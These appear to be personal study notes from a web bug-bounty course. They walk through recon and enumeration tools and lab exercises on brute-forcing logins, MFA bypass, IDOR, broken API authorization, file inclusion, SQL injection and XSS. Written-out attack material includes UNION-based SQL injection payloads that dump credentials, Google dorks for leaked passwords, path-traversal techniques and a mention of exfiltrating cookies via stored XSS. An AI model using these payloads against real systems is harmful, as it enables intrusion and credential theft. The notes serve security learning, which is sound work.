
Founds :
```
https://cwe.mitre.org/
```

![Pasted image 20261103162607.png](Images/Pasted%20image%2020261103162607.png)

for resetting the entire database:
```
localhost/init.php
```



# Reconnaissance 

### Web Technologies
```
https://builtwith.com/
wappalyzer Extension

curl -I -L https://azena.com
https://securityheaders.com/
https://www.ssllabs.com/ssltest/
```


# Directory Enumeration & Brute Forcing

#### Choose the One You Like:

##### FFUF
```
ffuf -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt:FUZZ -u http://azena.com/FUZZ

-mc 200,300     match status codes
-fc 401         Filter HTTP status codes from response
-r              follow redirects
-recursion      Scan Recursively
-H
-X
-b

see -help for more info

```

dirb
```
dirb https://azena.com
dirb https://azena.com -X .html,.php 

dirb for more info
```

dirbuster
```
dirbuster   it's a GUI
```

# Sub Domain Enumeration

##### google dorks: 
```
site:azena.com filetype:pdf password
site:azena.com -WWW -sotre

sites that can be useful : 
https://www.dorkgpt.com/
https://www.exploit-db.com/google-hacking-database
https://gist.github.com/sundowndev/283efaddbcf896ab405488330d1bbc06
```

##### crt.sh
```
https://crt.sh/

%.azena.com
```

##### SubFinder
```
subfinder -d azena.com -o azena.txt
```

##### assetfinder
```
a lightweight, open-source command-line tool written in Go that finds domains and subdomains related to a target domain

assetfinder azena.com
assetfinder azena.com | grep azena.com > azena2.txt
```

##### Amass
One of the best tools
```
amass enum -d azena.com > azena3.txt
```


#### Combining  Results 
```
cat azena.txt >> azena2.txt >> azena3.txt | sort -u > azenaFinal.txt
```

#### Checking live domains (http/https)
```
cat azenaFinal.txt | httprobe  > azenaAlive.txt
cat azenaFinal.txt | httprobe  -prefer-https > azenaAlive.txt
```

#### GoWitness
is a website screenshot utility that uses Chrome Headless to generate screenshots of web interfaces using the command line

before using it u need first to remove `https://` from azenaAlive.txt
```
gowitness scan file -f google.txt -s azenapics --driver gorod
```



# Burp Suite

![Pasted image 20261109005636.png](Images/Pasted%20image%2020261109005636.png)


![Pasted image 20261109005915.png](Images/Pasted%20image%2020261109005915.png)


![Pasted image 20261109004112.png](Images/Pasted%20image%2020261109004112.png)

![Pasted image 20261109003802.png](Images/Pasted%20image%2020261109003802.png)


#### Burp Extensions

```
PsychoPath
JS Link Finder
JS Miner
403 Bypasser
Autorize
Backslash Powred Scanner
Upload Scanner
Collaborator Everywhere
logger ++
```



# Authentication Attacks Labs 

## Auth 0x01

![Pasted image 20261109210705.png](Images/Pasted%20image%2020261109210705.png)


![Pasted image 20261109210835.png](Images/Pasted%20image%2020261109210835.png)

send request to intruder tab

![Pasted image 20261109211317.png](Images/Pasted%20image%2020261109211317.png)


![Pasted image 20261109213202.png](Images/Pasted%20image%2020261109213202.png)

click on "start attack": 

notice that there is a single request that doesn't has the invalid username and password massage
![Pasted image 20261109213249.png](Images/Pasted%20image%2020261109213249.png)


Another way:

![Pasted image 20261109213538.png](Images/Pasted%20image%2020261109213538.png)


![Pasted image 20261109214005.png](Images/Pasted%20image%2020261109214005.png)

![Pasted image 20261109221202.png](Images/Pasted%20image%2020261109221202.png)

notice that there r a lot of requests that have the same response size so let's use -fs 1814 to flitter the output:

![Pasted image 20261109221416.png](Images/Pasted%20image%2020261109221416.png)

![Pasted image 20261109221433.png](Images/Pasted%20image%2020261109221433.png)



## Auth 0x02

![Pasted image 20261109221700.png](Images/Pasted%20image%2020261109221700.png)

![Pasted image 20261109222030.png](Images/Pasted%20image%2020261109222030.png)


![Pasted image 20261109222710.png](Images/Pasted%20image%2020261109222710.png)


![Pasted image 20261109222504.png](Images/Pasted%20image%2020261109222504.png)


study the 3 requests :

notice that website generate a mfa code that can be : 1- used by multiple users  2- brute forced within a short time 
notice that MFA POST request has username parameter ,  change username2 = jeremy 

so now send a request with username2=jeremy&mfa=959291

![Pasted image 20261109223459.png](Images/Pasted%20image%2020261109223459.png)





## Authentication 0x3

![Pasted image 20261114123812.png](Images/Pasted%20image%2020261114123812.png)

the accounts that will be locked are the real accounts so we are gonna do  a user enumeration attack  ,  using cluster bomb attack   adding 5 passwords for each user so we can know which user r gonna get lock.


![Pasted image 20261114124831.png](Images/Pasted%20image%2020261114124831.png)

![Pasted image 20261114124842.png](Images/Pasted%20image%2020261114124842.png)

Notice that response length increased for certain users
![Pasted image 20261115082219.png](Images/Pasted%20image%2020261115082219.png)

![Pasted image 20261115082311.png](Images/Pasted%20image%2020261115082311.png)

![Pasted image 20261115082340.png](Images/Pasted%20image%2020261115082340.png)


when there is an account lockout feature , we can't do password brute forcing attack.
u can try common 4 used passwords for example and try your luck. 

to solve this lab try the following passwords:
```
password
password123
letmein
PASSWORD
```

**admin : letmein**
![Pasted image 20261115084927.png](Images/Pasted%20image%2020261115084927.png)


###### another way to do cluster bomb attack using ffuf

![Pasted image 20261115084120.png](Images/Pasted%20image%2020261115084120.png)


##### to read more about authentication :
```
https://appsecexplained.gitbook.io/appsecexplained/common-vulns/authentication
```


# Authorization Attacks Labs

##### Authorization OR Access control : defines what we're allowed to do.

##### three types of Access Control : 

###### 1) Vertical Access Control: Restrict access to functionality to specific users . for example restrict normal users to access admin panel page

###### 2) Horizontal Access Control: Restrict access to resources to specific users. for example, restrict user from access other user's profile 

###### 3) Context dependent Access Control: allow or restrict access based on application's current state. for example : an application may not allow u to check out if there is nothing in your cart


## LAB: Auth 0x04      IDOR 0X01 

**IDOR** stands for **Insecure Direct Object Reference**

a type of web application security vulnerability that occurs when an application uses user-supplied input (such as an ID number in a URL or request parameter) to directly access an internal object or database record without verifying whether the user has permission to see or modify it.




![Pasted image 20261116090254.png](Images/Pasted%20image%2020261116090254.png)

changing account = 1010 

![Pasted image 20261116090333.png](Images/Pasted%20image%2020261116090333.png)


u can use intruder to know admin's Id : 

![Pasted image 20261116092301.png](Images/Pasted%20image%2020261116092301.png)


![Pasted image 20261116092319.png](Images/Pasted%20image%2020261116092319.png)

```
┌──(kali㉿kali)-[~/Desktop/BugBounty_Course]
└─$ python3 numbers.py > num.txt
    
```

then load num.txt file on intruder payload:
![Pasted image 20261116092613.png](Images/Pasted%20image%2020261116092613.png)

![Pasted image 20261116092649.png](Images/Pasted%20image%2020261116092649.png)

![Pasted image 20261116092704.png](Images/Pasted%20image%2020261116092704.png)


## LAB: Auth 0x05     APIs 0x01


![Pasted image 20261116104011.png](Images/Pasted%20image%2020261116104011.png)

instead of using curl to send requests , i am gonna use burp suite repeater:

**LOGIN using jeremy and jessamy credentials** 
![Pasted image 20261116105901.png](Images/Pasted%20image%2020261116105901.png)

the response returned a JWT token which we can test it later for JWT attacks.

![Pasted image 20261116110124.png](Images/Pasted%20image%2020261116110124.png)

**Account Profile**

![Pasted image 20261116111035.png](Images/Pasted%20image%2020261116111035.png)

**Updating Account Profile:**

![Pasted image 20261116111455.png](Images/Pasted%20image%2020261116111455.png)

##### after discovering the website , noticed that there is a username parameter on the body request when updating account profile , so let's test if there is broken access control which called when talking about API testing  BFLA (Broken Function Level Authorization) 

![Pasted image 20261116111902.png](Images/Pasted%20image%2020261116111902.png)

changing username = jeremy  
notice that we updated jeremy's Profile using jessamy's JWT
the vulnerability occurred  because that the application didn't checks the username value inside JWT equals username body parameter value  

![Pasted image 20261116112005.png](Images/Pasted%20image%2020261116112005.png)

so there is a BFLA  

## Auth 0x06   APIs 0x01

this lab is the same as the previous one but this time there is a page where Application checks username inside JWT equals username body parameter value

![Pasted image 20261116115222.png](Images/Pasted%20image%2020261116115222.png)

notice that application returned an error cuzz we tried to update jeremy's profile using jessamy's JWT


#### Authorize Plugin:
**A Burp suite plugin that we can use for testing  authorization in a fast way**

in Authorize tab click on users tab then add Jessamy's JWT 
![Pasted image 20261116120931.png](Images/Pasted%20image%2020261116120931.png)

![Pasted image 20261116121755.png](Images/Pasted%20image%2020261116121755.png)

send a request to account.php and account2.php using jeremy's JWT 
![Pasted image 20261116121915.png](Images/Pasted%20image%2020261116121915.png)


![Pasted image 20261116121907.png](Images/Pasted%20image%2020261116121907.png)


![Pasted image 20261116121720.png](Images/Pasted%20image%2020261116121720.png)

Notice that Authorize plugin sent a request to both account.php and account2.php using jessamy's JWT.
Authorize Plugin showed that account.php is bypassed means it updated jeremy's profile using jessamy's JWT succesfully 
but account2.php is Enforced means we failed to update jeremy's profile using Jessamy's JWT




# Difference Between Path Traversal - LFI - RFI - File Upload  Vulnerabilities 


![Pasted image 20261116154842.png](Images/Pasted%20image%2020261116154842.png)


i really recommended u to visit  to Visit this link for  file inclusion payloads attacks
```
https://github.com/swisskyrepo/payloadsallthethings
```

 File inclusion 0x01

![Pasted image 20261116160433.png](Images/Pasted%20image%2020261116160433.png)

looks like we can do a path-traversal , LFI 
first we need to know the type of operating system used
using **Wappalyzer extension**
![Pasted image 20261116160735.png](Images/Pasted%20image%2020261116160735.png)

so it's a Linux operating system.

using `../` sequences 
![Pasted image 20261116160815.png](Images/Pasted%20image%2020261116160815.png)



i really recommended u to visit  to Visit this link for  file inclusion payloads attacks
```
https://github.com/swisskyrepo/payloadsallthethings
```

or on burp suite :
![Pasted image 20261116161350.png](Images/Pasted%20image%2020261116161350.png)

![Pasted image 20261116161439.png](Images/Pasted%20image%2020261116161439.png)

![Pasted image 20261116161533.png](Images/Pasted%20image%2020261116161533.png)

![Pasted image 20261116161551.png](Images/Pasted%20image%2020261116161551.png)

![Pasted image 20261116161600.png](Images/Pasted%20image%2020261116161600.png)


## File Inclusion 0x02

![Pasted image 20261116163004.png](Images/Pasted%20image%2020261116163004.png)


![Pasted image 20261116165515.png](Images/Pasted%20image%2020261116165515.png)
notice that filename = files/meringue.txt  , so there is a filter 

try url encoding 
![Pasted image 20261116165624.png](Images/Pasted%20image%2020261116165624.png)

also try for double url encoding
![Pasted image 20261116165708.png](Images/Pasted%20image%2020261116165708.png)


  notice that  application removing `../` sequences but let me see whether application removing `../` sequences non recursively 

![Pasted image 20261116165737.png](Images/Pasted%20image%2020261116165737.png)

so there is a path traversal vuln

let's see if there is a RFI :

Most of the filter bypasses from LFI section can be reused for RFI.

![Pasted image 20261116170104.png](Images/Pasted%20image%2020261116170104.png)

![Pasted image 20261116170200.png](Images/Pasted%20image%2020261116170200.png)

so there is a RFI vulnerability. 


another thing we can do , using wrapper
![Pasted image 20261116171541.png](Images/Pasted%20image%2020261116171541.png)

```
https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/File%20Inclusion/Wrappers.md
```


![Pasted image 20261116171414.png](Images/Pasted%20image%2020261116171414.png)

so let's read database file's content

![Pasted image 20261116172159.png](Images/Pasted%20image%2020261116172159.png)

decode as base64:
![Pasted image 20261116172434.png](Images/Pasted%20image%2020261116172434.png)

```
<?php

$servername = "bb-db";
$username = "bb-labs-user";
$password = "bb-labs-password";
$dbname = "bb-labs";

$conn = new mysqli($servername, $username, $password, $dbname);

if ($conn->connect_error) {
    die("Connection failed: " . $conn->connect_error);
}

```



# SQL Injection 0x01


![Pasted image 20261130164144.png](Images/Pasted%20image%2020261130164144.png)

![Pasted image 20261130164432.png](Images/Pasted%20image%2020261130164432.png)

probably the SQL command used was :  
```
SELECT username,email FROM users WHERE username='USER-SUPPLIED-INPUT'
```


![Pasted image 20261130190009.png](Images/Pasted%20image%2020261130190009.png)

notice that server handles syntax errors

first let's try to detect database type:

```
' UNION SELECT NULL,NULL,NULL '
```

![Pasted image 20261130190206.png](Images/Pasted%20image%2020261130190206.png)

so it's not an oracle database .

```
' UNION SELECT v@@version,NULL,NULL-- 	     (Microsoft , MySQL)

' UNION SELECT version(),NULL,NULL-- - 	     (PostgreSQL) 
```

![Pasted image 20261130190318.png](Images/Pasted%20image%2020261130190318.png)

so the database type used was PostgreSQL


now we want to extract information about from the database but we need first to know which columns are string data type .

```
' UNION SELECT 'a',NULL,'b' -- -
```

![Pasted image 20261130190600.png](Images/Pasted%20image%2020261130190600.png)


now listing all tables used on this database:
```
' UNION SELECT table_name,NULL,NULL FROM information_schema.tables -- -
```

![Pasted image 20261130190657.png](Images/Pasted%20image%2020261130190657.png)

for this lab the there is a table called injection0x01

```
' UNION SELECT column_name, NULL,NULL FROM information_schema.columns WHERE table_name='injection0x01' -- -
```
![Pasted image 20261130190824.png](Images/Pasted%20image%2020261130190824.png)


```
' UNION SELECT username, NULL,password FROM injection0x01 -- -
```

![Pasted image 20261130191145.png](Images/Pasted%20image%2020261130191145.png)


## SQL Injection 0x02

![Pasted image 20261130191220.png](Images/Pasted%20image%2020261130191220.png)


probably the SQL command used was :  
```
SELECT * FROM users WHERE username='USR-SUPP' AND password='USR-SUPP'
```



## XSS 0x01


![Pasted image 20261130172501.png](Images/Pasted%20image%2020261130172501.png)


![Pasted image 20261130172456.png](Images/Pasted%20image%2020261130172456.png)

notice that there is an XSS vulnerability cuzz `newItem.innerHTML= USER-SUPPLIED-INPUT`


![Pasted image 20261130173255.png](Images/Pasted%20image%2020261130173255.png)

![Pasted image 20261130173311.png](Images/Pasted%20image%2020261130173311.png)

###### **This type of XSS called Self-XSS**



## XSS 0x02  (STORED XSS)

![Pasted image 20261130173825.png](Images/Pasted%20image%2020261130173825.png)

notice that our comment got stored on database and anyone can view it .

![Pasted image 20261130173904.png](Images/Pasted%20image%2020261130173904.png)

![Pasted image 20261130173915.png](Images/Pasted%20image%2020261130173915.png)

###### so we can do a malicious payload such as sending victim's cookies to an external server that i host


## XSS 0x03


